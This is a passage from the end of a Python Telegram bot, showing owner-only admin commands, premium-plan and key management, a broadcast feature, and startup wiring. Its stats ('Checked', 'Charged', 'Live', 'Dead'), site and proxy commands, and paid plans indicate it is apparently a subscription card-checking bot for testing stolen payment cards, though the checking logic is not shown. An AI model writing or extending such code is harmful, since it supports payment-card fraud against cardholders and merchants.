    msg = await update.message.reply_text(f"📢 broadcasting to {len(uids)}…")
    for u in uids:
        try:
            await ctx.bot.send_message(u, text, parse_mode=ParseMode.MARKDOWN)
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            failed += 1
    await msg.edit_text(f"✅ `{sent}` · ❌ `{failed}`", parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_userinfo(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text("usage: `/userinfo <uid>`", parse_mode=ParseMode.MARKDOWN)
    try:
        uid = int(ctx.args[0])
    except ValueError:
        return await update.message.reply_text("bad uid")
    u = await db_user_get(uid)
    if not u:
        return await update.message.reply_text("not found")
    s = await db_stats_get(uid)
    exp_s = datetime.fromtimestamp(u.get("plan_expires") or 0, IST).strftime("%d %b %Y") if u.get("plan_expires") else "—"
    await update.message.reply_text(
        f"👤 *User* `{uid}`\n@{u.get('username','—')}\n"
        f"Plan {_plan_badge(u.get('plan','free'))} · Expires `{exp_s}`\n\n"
        f"Checked `{s['checked']}` · Charged `{s['charged']}` · Live `{s['live']}` · "
        f"Dead `{s['dead']}` · Err `{s['errors']}` · APIErr `{s['api_errors']}`",
        parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_giveplan(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if len(ctx.args) < 2:
        return await update.message.reply_text("usage: `/giveplan <uid> <days>`", parse_mode=ParseMode.MARKDOWN)
    try:
        uid, days = int(ctx.args[0]), int(ctx.args[1])
    except ValueError:
        return await update.message.reply_text("bad numbers")
    async with aiosqlite.connect(DB_PATH) as db:
        exp = int(time.time()) + days * 86400
        await db.execute(
            "INSERT INTO users (user_id, plan, plan_expires, first_seen, last_seen) VALUES (?,?,?,?,?) "
            "ON CONFLICT(user_id) DO UPDATE SET plan='premium', plan_expires=excluded.plan_expires",
            (uid, "premium", exp, int(time.time()), int(time.time())))
        await db.commit()
    await update.message.reply_text(f"✅ {uid} → premium {days}d")


@_owner_only
async def cmd_revoke(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text("usage: `/revoke KEY`", parse_mode=ParseMode.MARKDOWN)
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("UPDATE keys SET revoked=1 WHERE key=?", (ctx.args[0],))
        await db.commit()
    await update.message.reply_text("✅ revoked")


async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if q.data == "buy":
        await q.message.reply_text(f"💎 Contact owner: {OWNER_LINK}", disable_web_page_preview=True)
    elif q.data == "stats":
        s = await db_stats_get(q.from_user.id)
        await q.message.reply_text(
            f"Checked `{s['checked']}` · Charged `{s['charged']}` · Live `{s['live']}` · Dead `{s['dead']}`",
            parse_mode=ParseMode.MARKDOWN)


# ─────────────── boot ───────────────
async def _on_startup(app):
    await db_init()
    _client_get()
    print(f"{BOT_NAME} v4 up · {len(APIS)} APIs · x{BATCH_CONCURRENCY} parallel")


async def _on_shutdown(app):
    global _client
    if _client and not _client.is_closed:
        await _client.aclose()


def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN missing")
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(_on_startup)
        .post_shutdown(_on_shutdown)
        .build()
    )
    handlers = [
        ("start", cmd_start),
        ("chk", cmd_chk), ("stop", cmd_stop),
        ("stats", cmd_stats), ("redeem", cmd_redeem), ("buy", cmd_buy),
        ("admin", cmd_admin),
        ("addsites", cmd_addsites), ("mysites", cmd_mysites), ("clearsites", cmd_clearsites),
        ("addpxy", cmd_addpxy), ("myproxy", cmd_myproxy), ("clearpxy", cmd_clearpxy),
        ("genkey", cmd_genkey), ("broadcast", cmd_broadcast),
        ("userinfo", cmd_userinfo), ("giveplan", cmd_giveplan), ("revoke", cmd_revoke),
    ]
    for name, fn in handlers:
        app.add_handler(CommandHandler(name, fn))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()